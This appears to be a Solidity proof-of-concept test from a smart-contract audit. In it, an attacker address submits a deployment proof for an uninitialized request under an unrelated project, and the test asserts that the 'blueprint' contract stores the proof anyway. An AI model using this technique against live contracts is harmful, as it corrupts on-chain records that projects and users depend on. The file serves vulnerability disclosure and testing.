// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_23_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        _attacker(attacker);

        // Create an unrelated project B
        vm.prank(address(0xB0B));
        bytes32 projectIdB = blueprint.createProjectID();

        // requestID_A is in Status.Init (nonexistent request)
        bytes32 requestIDA = keccak256("init_request_id");

        // Attacker (authorized worker for requestID_A) submits proof under projectId_B
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectIdB, requestIDA, "proof");

        // Vulnerability: proof stored despite Init status / mismatched project
        assertEq(blueprint.getDeploymentProof(requestIDA), "proof", "proof not stored");
    }
}
